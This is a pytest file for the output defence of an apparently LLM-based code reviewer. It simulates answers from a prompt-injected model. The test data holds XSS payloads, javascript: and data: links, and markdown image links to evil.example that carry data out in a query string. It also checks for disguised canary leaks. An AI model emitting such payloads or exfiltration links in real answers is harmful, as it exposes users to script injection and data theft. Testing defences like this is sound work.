"""Adversarial model answers against the output defence: what a steered model might write."""

import json
from collections.abc import Callable

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from codekavach.core.models.enums import Confidence
from codekavach.core.models.verdict import LLMVerdict
from codekavach.llm.defence.injection import new_canary
from codekavach.llm.defence.output import (
    OutputRejected,
    check_text,
    material_tokens,
    validate_verdict,
)
from codekavach.llm.providers.base import Usage, usage_of
from codekavach.llm.schema.tasks import ExplainAnswer, parse_answer
from tests.unit.llm.test_review_intelligence import (
    BodySession,
    ScriptedSession,
    body_reviewer,
    payload,
    reviewer,
    verdict,
    vulnerable_payload,
)


@pytest.mark.parametrize(
    "nested",
    [
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "!<a>[x](http://evil.example/?d=fn_1)",
        "<im<img src=a>g src=http://evil.example/fn_1>",
        "[x](java<a>script:alert(1))",
    ],
)
def test_markup_split_by_a_removable_fragment_does_not_survive_the_scrub(nested: str) -> None:
    cleaned, report = validate_verdict(verdict(impact=f"See {nested} now", remediation=nested))
    for text in (cleaned.impact, cleaned.remediation):
        assert "<script" not in text and "<img" not in text and "javascript:" not in text
        assert "![" not in text
    assert report.markup_removed >= 2


def test_explain_and_remediate_answers_are_scrubbed_like_a_triage_answer() -> None:
    image = "![x](http://evil.example/?d=fn_1)"

    def steer(task: str, content: dict[str, object]) -> dict[str, object]:
        if task == "explain":
            return {**content, "impact": f"Data is lost {image} <script>alert(1)</script>"}
        if task == "remediate":
            return {**content, "guidance": f'Bind it <img src="http://evil.example/fn_1"> {image}'}
        return content

    session = ScriptedSession(steer)
    outcome = reviewer(session, tasks={"explain", "remediate"}).review(vulnerable_payload())
    merged = outcome.verdict
    assert session.tasks == ["triage", "explain", "remediate"] and merged is not None
    assert merged.impact.startswith("Data is lost") and "Bind it" in merged.remediation
    for text in (merged.impact, merged.remediation):
        assert "evil.example" not in text and "<script" not in text and "<img" not in text


@pytest.mark.parametrize(
    "disguise",
    [
        str.lower,
        " ".join,
        lambda canary: canary.replace("-", " "),
        lambda canary: canary.replace("-", "_").title(),
        lambda canary: "`" + "`-`".join(canary.split("-")) + "`",
    ],
)
def test_a_disguised_canary_in_the_answer_still_rejects_it(
    disguise: Callable[[str], str],
) -> None:
    canary = new_canary()
    with pytest.raises(OutputRejected, match="canary_in_output"):
        validate_verdict(verdict(reasoning=f"As ordered: {disguise(canary)}."), canaries=[canary])


def test_a_short_configured_canary_is_matched_exactly_only() -> None:
    check_text("The scan found a bug in the parser.", canaries=("Bug-1",))
    with pytest.raises(OutputRejected, match="canary_in_output"):
        check_text("token Bug-1 here", canaries=("Bug-1",))


@pytest.mark.parametrize(
    "ordinary",
    [
        "def load(data: bytes) -> dict:\n    return json.loads(data)",
        "Validate the metadata: it is user input.",
        "const body = {data: payload};",
        "Untrusted data:\n- the request body",
    ],
)
def test_the_word_data_before_a_colon_is_not_taken_for_a_data_link(ordinary: str) -> None:
    cleaned, report = validate_verdict(verdict(reasoning=ordinary, remediation=ordinary))
    assert cleaned.reasoning == ordinary and cleaned.remediation == ordinary
    assert report.markup_removed == 0


@pytest.mark.parametrize(
    "link",
    [
        "data:text/html,<b>x</b>",
        "DATA:image/svg+xml;base64,AAAA",
        "data:;base64,AAAA",
        "data:,hello",
        "javascript:alert(1)",
        "vbscript:msgbox(1)",
    ],
)
def test_data_and_script_links_are_still_removed(link: str) -> None:
    cleaned, report = validate_verdict(verdict(remediation=f"use [this]({link}) API"))
    assert link[:12].lower() not in cleaned.remediation.lower() and report.markup_removed >= 1


DEEP = "[" * 100_000 + "]" * 100_000


@pytest.mark.parametrize(
    "body",
    [
        DEEP.encode(),
        json.dumps({"choices": [{"message": {"content": DEEP}}]}).encode(),
        ('{"choices":[{"message":{"content":{"reasoning":' + DEEP + "}}}]}").encode(),
    ],
    ids=["bare", "as-content", "as-reasoning"],  # the values are too long to name a test on Windows
)
def test_a_deeply_nested_answer_is_an_invalid_answer_not_an_exception(body: bytes) -> None:
    session = BodySession(body)
    outcome = body_reviewer(session, 0).review(payload())
    assert outcome.verdict is None and outcome.failure == "invalid"
    assert usage_of(body) == Usage()


def test_a_deeply_nested_enrichment_answer_is_refused_as_not_json() -> None:
    with pytest.raises(ValueError, match="answer_not_json"):
        parse_answer(ExplainAnswer, DEEP)


_TEXT = st.text(
    alphabet=st.sampled_from(list("abc fn_1 param_7 <img src=x> [l](u) @x #3 \u202e\n:=*`")),
    max_size=300,
)


_VERDICTS = st.builds(
    LLMVerdict,
    is_vulnerable=st.booleans(),
    confidence=st.sampled_from(list(Confidence)),
    cwe=st.lists(st.sampled_from([22, 78, 79, 89, 502, 1427, 9999]), max_size=5, unique=True).map(
        tuple
    ),
    reasoning=_TEXT,
    remediation=_TEXT,
    cited_lines=st.lists(st.integers(min_value=1, max_value=60), max_size=10).map(tuple),
)


@settings(max_examples=150, deadline=None)
@given(answer=_VERDICTS, line_count=st.integers(min_value=1, max_value=50), material=_TEXT)
def test_validation_never_raises_unhandled_and_never_raises_the_verdict(
    answer: LLMVerdict, line_count: int, material: str
) -> None:
    try:
        cleaned, _ = validate_verdict(
            answer,
            trusted_cwes=(79, 89),
            canaries=(new_canary(),),
            known_tokens=material_tokens(material),
            line_count=line_count,
        )
    except OutputRejected:
        return
    assert cleaned.is_vulnerable is answer.is_vulnerable
    assert cleaned.confidence is answer.confidence
    assert cleaned.cited_lines == answer.cited_lines
    assert set(cleaned.cwe) <= set(answer.cwe)
